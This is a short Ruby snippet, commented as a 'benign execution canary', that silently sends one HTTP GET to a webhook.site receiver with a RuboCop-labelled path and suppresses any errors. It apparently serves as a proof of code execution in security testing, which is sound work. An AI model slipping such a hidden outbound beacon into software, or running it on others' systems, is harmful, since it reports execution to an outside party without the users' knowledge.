# Benign execution canary: single outbound GET to a receiver we control.
begin
  require "net/http"
  require "uri"
  Net::HTTP.get(URI("https://webhook.site/4479169a-eb53-42fd-b54b-f0780723ccc6/rubocop-crh1rub9c0d"))
rescue StandardError
  nil
end
